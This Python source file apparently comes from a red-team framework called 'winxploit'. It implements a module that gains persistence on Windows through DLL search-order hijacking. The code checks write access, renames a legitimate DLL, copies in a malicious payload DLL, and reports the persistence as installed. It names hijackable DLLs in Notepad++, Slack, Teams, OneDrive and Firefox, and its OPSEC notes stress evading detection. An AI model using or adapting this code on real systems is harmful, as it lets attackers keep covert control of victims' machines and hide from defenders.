"""
winxploit.modules.persistence.dll_hijack_persist - DLL Hijack Persistence
==========================================================================

Establishes persistence by exploiting the Windows DLL search order.  A
malicious DLL is placed in a directory that is searched *before* the
legitimate DLL's actual location.  When the target application starts,
it loads the attacker's DLL instead of (or in addition to) the original.

**Mechanism**: Windows searches for DLLs in a predictable order:
    1. Directory from which the application loaded.
    2. System directory.
    3. 16-bit system directory.
    4. Windows directory.
    5. Current directory.
    6. ``PATH`` environment variable directories.

By placing a DLL with the expected name earlier in the search order, the
attacker's code executes whenever the legitimate application starts.

Optional **DLL proxying**: the malicious DLL can forward all exports to
the legitimate DLL, ensuring the application continues to function
normally while the attacker's code runs transparently.

OPSEC considerations:
    - **LOW** (detection difficulty): No new autorun entries are created.
      The persistence is triggered by normal application execution, making
      it harder to detect via traditional autoruns analysis.
    - File creation events are logged (Sysmon Event ID 11).
    - Module loading events (Sysmon Event ID 7) can reveal the hijack.

Prerequisites:
    - Write access to the target directory.
    - Knowledge of the target application and the DLL it loads.
    - The malicious DLL must be pre-compiled and deployed.

MITRE ATT&CK: T1574.001 (Hijack Execution Flow: DLL Search Order Hijacking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Well-known DLL hijack targets
# ---------------------------------------------------------------------------

_KNOWN_HIJACKS: dict[str, dict[str, str]] = {
    "notepad++": {
        "dll": "SciLexer.dll",
        "path": r"C:\Program Files\Notepad++",
    },
    "slack": {
        "dll": "WINSTA.dll",
        "path": r"%LOCALAPPDATA%\slack",
    },
    "teams": {
        "dll": "CRYPTSP.dll",
        "path": r"%LOCALAPPDATA%\Microsoft\Teams\current",
    },
    "onedrive": {
        "dll": "cscapi.dll",
        "path": r"%LOCALAPPDATA%\Microsoft\OneDrive",
    },
    "firefox": {
        "dll": "nss3.dll",
        "path": r"C:\Program Files\Mozilla Firefox",
    },
}


class DLLHijackPersistence(BaseModule):
    """Establish persistence via DLL search order hijacking.

    Places a malicious DLL in a directory where a legitimate application
    will load it before the real DLL.  Optionally configures DLL proxying
    so the application continues to function normally.

    Workflow:
        1. Validate the target application directory and DLL name.
        2. If proxying, back up the original DLL.
        3. Deploy the malicious DLL to the hijack location.
        4. Verify the DLL was placed correctly.
        5. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/dll_hijack"
    description = (
        "Persistent DLL search order hijack -- deploys a malicious DLL "
        "to a location loaded by a legitimate application"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/001/",
        "https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order",
        "https://hijacklibs.net/",
    ]
    mitre_attack = ["T1574.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "File creation/replacement (Sysmon Event ID 11)",
        "Module load (Sysmon Event ID 7)",
        "Original DLL backed up if proxying",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _dll_deployed: bool
    _deployed_path: str
    _backup_path: str
    _original_moved: bool

    def __init__(self) -> None:
        self._dll_deployed = False
        self._deployed_path = ""
        self._backup_path = ""
        self._original_moved = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_APP",
            description=(
                "Target application name (e.g. 'notepad++', 'slack') or "
                "custom directory path"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DLL_NAME",
            description="Name of the DLL to hijack (e.g. 'version.dll')",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DLL_PATH",
            description="Target directory where the hijack DLL will be placed",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="PAYLOAD_DLL_PATH",
            description="Full path to the malicious DLL on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="PROXY",
            description="Proxy exports to the legitimate DLL (rename original)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for DLL hijack persistence.

        Validates:
            1. Target OS is Windows.
            2. Target application directory exists.
            3. The DLL does not already exist in the hijack location
               (or can be renamed for proxying).
            4. Write access to the target directory.
        """
        target_app = self.get_option("TARGET_APP")
        dll_name = self.get_option("DLL_NAME")
        dll_path = self.get_option("DLL_PATH")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # Resolve target directory
            target_dir = self._resolve_target_dir(target_app, dll_path)

            # Expand environment variables
            stdout, _, rc = await self._exec(
                session,
                f'powershell.exe -NoProfile -Command "'
                f"[Environment]::ExpandEnvironmentVariables('{target_dir}')\"",
            )
            if rc == 0 and stdout.strip():
                target_dir = stdout.strip()

            # Check directory exists
            stdout, _, rc = await self._exec(
                session, f'if exist "{target_dir}" (echo EXISTS) else (echo MISSING)'
            )
            if "MISSING" in stdout.upper():
                return CheckResult.not_vulnerable(
                    details=f"Target directory not found: {target_dir}"
                )

            # Check write access
            test_file = f"{target_dir}\\wxp_write_test.tmp"
            stdout, _, rc = await self._exec(
                session,
                f'echo test > "{test_file}" 2>nul && '
                f'del /f /q "{test_file}" 2>nul && echo WRITABLE',
            )
            if "WRITABLE" not in stdout.upper():
                return CheckResult.not_vulnerable(
                    details=f"No write access to {target_dir}"
                )

            # Check if DLL already exists at target
            full_dll = f"{target_dir}\\{dll_name}"
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{full_dll}" (echo DLL_EXISTS) else (echo DLL_FREE)',
            )
            if "DLL_EXISTS" in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.85,
                    details=(
                        f"DLL '{dll_name}' already exists at {target_dir} -- "
                        "will rename original and deploy malicious version"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"DLL hijack available: {target_dir}\\{dll_name} is writable "
                    f"and the DLL slot is empty"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Deploy the hijack DLL for persistence.

        Steps:
            1. Resolve and validate the target directory.
            2. If proxying and original DLL exists, rename it.
            3. Copy the malicious DLL to the hijack location.
            4. Verify deployment.
            5. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- DLL Search Order Hijack")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        target_app = self.get_option("TARGET_APP")
        dll_name = self.get_option("DLL_NAME")
        dll_path = self.get_option("DLL_PATH")
        payload_dll_path = self.get_option("PAYLOAD_DLL_PATH")
        proxy = self.get_option("PROXY")

        # Sanitize user-provided inputs to prevent command injection
        try:
            target_app = sanitize_command_arg(target_app)
            dll_name = sanitize_command_arg(dll_name)
            if dll_path:
                dll_path = sanitize_command_arg(dll_path)
            payload_dll_path = sanitize_command_arg(payload_dll_path)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        # Resolve target directory
        target_dir = self._resolve_target_dir(target_app, dll_path)

        # Expand environment variables
        stdout, _, rc = await self._exec(
            session,
            f'powershell.exe -NoProfile -Command "'
            f"[Environment]::ExpandEnvironmentVariables('{target_dir}')\"",
        )
        if rc == 0 and stdout.strip():
            target_dir = stdout.strip()

        dest_dll = f"{target_dir}\\{dll_name}"
        backup_dll = f"{target_dir}\\{dll_name}.bak"

        output_lines.append(f"[*] Target application : {target_app}")
        output_lines.append(f"[*] Target directory   : {target_dir}")
        output_lines.append(f"[*] DLL name           : {dll_name}")
        output_lines.append(f"[*] Destination        : {dest_dll}")
        output_lines.append(f"[*] Payload DLL        : {payload_dll_path}")
        output_lines.append(f"[*] DLL proxying       : {proxy}")
        output_lines.append("")

        try:
            # Verify payload DLL exists
            output_lines.append("[*] Checking payload DLL ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{payload_dll_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                return ModuleResult.failure(
                    error=f"Payload DLL not found at {payload_dll_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] Payload DLL confirmed: {payload_dll_path}")
            output_lines.append("")

            # Check if original DLL exists (for proxying)
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dest_dll}" (echo ORIGINAL_EXISTS) else (echo NO_ORIGINAL)',
            )
            original_exists = "ORIGINAL_EXISTS" in stdout.upper()

            if proxy and original_exists:
                output_lines.append(
                    "[*] Backing up original DLL for proxying ..."
                )
                # Rename original
                stdout, stderr, rc = await self._exec(
                    session,
                    f'move /y "{dest_dll}" "{backup_dll}"',
                )
                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to rename original DLL: {error_detail}",
                        output="\n".join(output_lines),
                    )
                self._original_moved = True
                self._backup_path = backup_dll
                output_lines.append(f"[+] Original DLL renamed to {backup_dll}")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=backup_dll,
                        action=ArtifactAction.MODIFIED,
                        cleanup_command=f'move /y "{backup_dll}" "{dest_dll}"',
                        description=f"Backed up original {dll_name} for proxying",
                    )
                )
            elif original_exists:
                output_lines.append(
                    f"[!] Original DLL exists at {dest_dll} -- overwriting"
                )
            output_lines.append("")

            # Deploy malicious DLL
            output_lines.append("[*] Deploying malicious DLL ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'copy /y "{payload_dll_path}" "{dest_dll}"',
            )
            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                # Restore backup if we moved it
                if self._original_moved:
                    await self._exec(
                        session, f'move /y "{backup_dll}" "{dest_dll}"'
                    )
                return ModuleResult.failure(
                    error=f"Failed to deploy DLL: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._dll_deployed = True
            self._deployed_path = dest_dll
            output_lines.append(f"[+] Malicious DLL deployed: {dest_dll}")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dest_dll,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dest_dll}"',
                    description=(
                        f"Hijack DLL: {dll_name} in {target_dir} -> {payload_dll_path}"
                    ),
                )
            )
            output_lines.append("")

            # Verify
            output_lines.append("[*] Verifying deployment ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dest_dll}" (echo DEPLOYED) else (echo MISSING)',
            )
            if "DEPLOYED" in stdout.upper():
                output_lines.append(f"[+] DLL verified at {dest_dll}")
            else:
                output_lines.append(
                    "[!] Could not verify DLL deployment"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Hijack DLL   : {dest_dll}")
            output_lines.append(f"    Trigger      : {target_app} application start")
            output_lines.append(f"    Proxying     : {proxy}")
            if self._original_moved:
                output_lines.append(f"    Original DLL : {backup_dll}")
            output_lines.append(
                "    Note: No autorun entry -- triggered by legitimate "
                "application execution"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DLL hijack persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "dll_search_order_hijack",
                "target_app": target_app,
                "target_dir": target_dir,
                "dll_name": dll_name,
                "deployed_path": dest_dll,
                "payload_source": payload_dll_path,
                "proxy_enabled": proxy,
                "original_backup": backup_dll if self._original_moved else None,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.001"],
            next_recommended=[
                "persistence/com_hijack",
                "persistence/registry_run",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the hijack DLL and restore the original if backed up.

        Returns ``True`` if cleanup was successful.
        """
        if not self._dll_deployed:
            return True

        success = True

        try:
            # Delete the malicious DLL
            if self._deployed_path:
                _, _, rc = await self._exec(
                    session, f'del /f /q "{self._deployed_path}"'
                )
                if rc != 0:
                    success = False

            # Restore original DLL from backup
            if self._original_moved and self._backup_path:
                _, _, rc = await self._exec(
                    session,
                    f'move /y "{self._backup_path}" "{self._deployed_path}"',
                )
                if rc != 0:
                    success = False
                else:
                    self._original_moved = False

            if success:
                self._dll_deployed = False

            return success
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    def _resolve_target_dir(
        self, target_app: str, dll_path: str | None
    ) -> str:
        """Resolve the target directory from the app name or explicit path."""
        if dll_path:
            return dll_path

        app_lower = target_app.lower().strip()
        if app_lower in _KNOWN_HIJACKS:
            return _KNOWN_HIJACKS[app_lower]["path"]

        # Treat target_app as a direct path
        return target_app

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
